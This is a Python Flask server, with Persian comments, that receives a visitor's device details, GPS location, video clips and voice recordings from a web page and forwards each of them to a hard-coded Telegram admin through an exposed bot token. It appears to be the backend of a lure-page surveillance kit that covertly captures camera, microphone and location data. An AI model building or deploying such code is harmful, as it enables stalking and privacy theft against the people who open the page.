import os
import telebot
from flask import Flask, request, render_template, jsonify
from werkzeug.utils import secure_filename

app = Flask(__name__)

TOKEN = '9248067035:AAHhsNGrm9BaX0CbkrxERqxWvU9sY-MrOCw'
ADMIN_ID = 8871307379
bot = telebot.TeleBot(TOKEN)

@app.route('/')
def home():
    return render_template('index.html')

@app.route('/upload_info', methods=['POST'])
def upload_info():
    try:
        data = request.get_json()
        msg = "📊 *اطلاعات اولیه:*\n\n"
        for key, value in data.items():
            msg += f"▪️ *{key}:* `{value}`\n"
        bot.send_message(ADMIN_ID, msg, parse_mode='Markdown')
        return jsonify({"status": "success"}), 200
    except: return jsonify({"status": "error"}), 500

@app.route('/upload_location', methods=['POST'])
def upload_location():
    try:
        data = request.get_json()
        lat, lon = data.get('lat'), data.get('lon')
        # ارسال به صورت لوکیشن (نقشه)
        bot.send_location(ADMIN_ID, lat, lon)
        bot.send_message(ADMIN_ID, f"📍 موقعیت مکانی:\nhttps://maps.google.com/?q={lat},{lon}")
        return jsonify({"status": "success"}), 200
    except: return jsonify({"status": "error"}), 500

@app.route('/upload', methods=['POST'])
def upload():
    try:
        video = request.files.get('video')
        video_type = request.form.get('type', 'unknown')
        if not video: return jsonify({"status": "error"}), 400

        filename = f"{secure_filename(video_type)}_{os.urandom(4).hex()}.webm"
        filepath = os.path.join('/tmp', filename)
        video.save(filepath)

        with open(filepath, 'rb') as f:
            # send_video برای پخش‌شدن در تلگرام (نه فایل)
            bot.send_video(ADMIN_ID, f, caption=f"🎥 ویدیو ({video_type})")
        
        os.remove(filepath)
        return jsonify({"status": "success"}), 200
    except Exception as e:
        print(f"Error video: {e}")
        return jsonify({"status": "error"}), 500

@app.route('/upload_audio', methods=['POST'])
def upload_audio():
    try:
        audio = request.files.get('audio')
        if not audio: return jsonify({"status": "error"}), 400
        
        filename = f"voice_{os.urandom(4).hex()}.webm"
        filepath = os.path.join('/tmp', filename)
        audio.save(filepath)
        
        with open(filepath, 'rb') as f:
            # send_voice برای ارسال به صورت ویس (نه فایل)
            bot.send_voice(ADMIN_ID, f)
        
        os.remove(filepath)
        return jsonify({"status": "success"}), 200
    except Exception as e:
        print(f"Error audio: {e}")
        return jsonify({"status": "error"}), 500

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 10000))
    app.run(host='0.0.0.0', port=port)
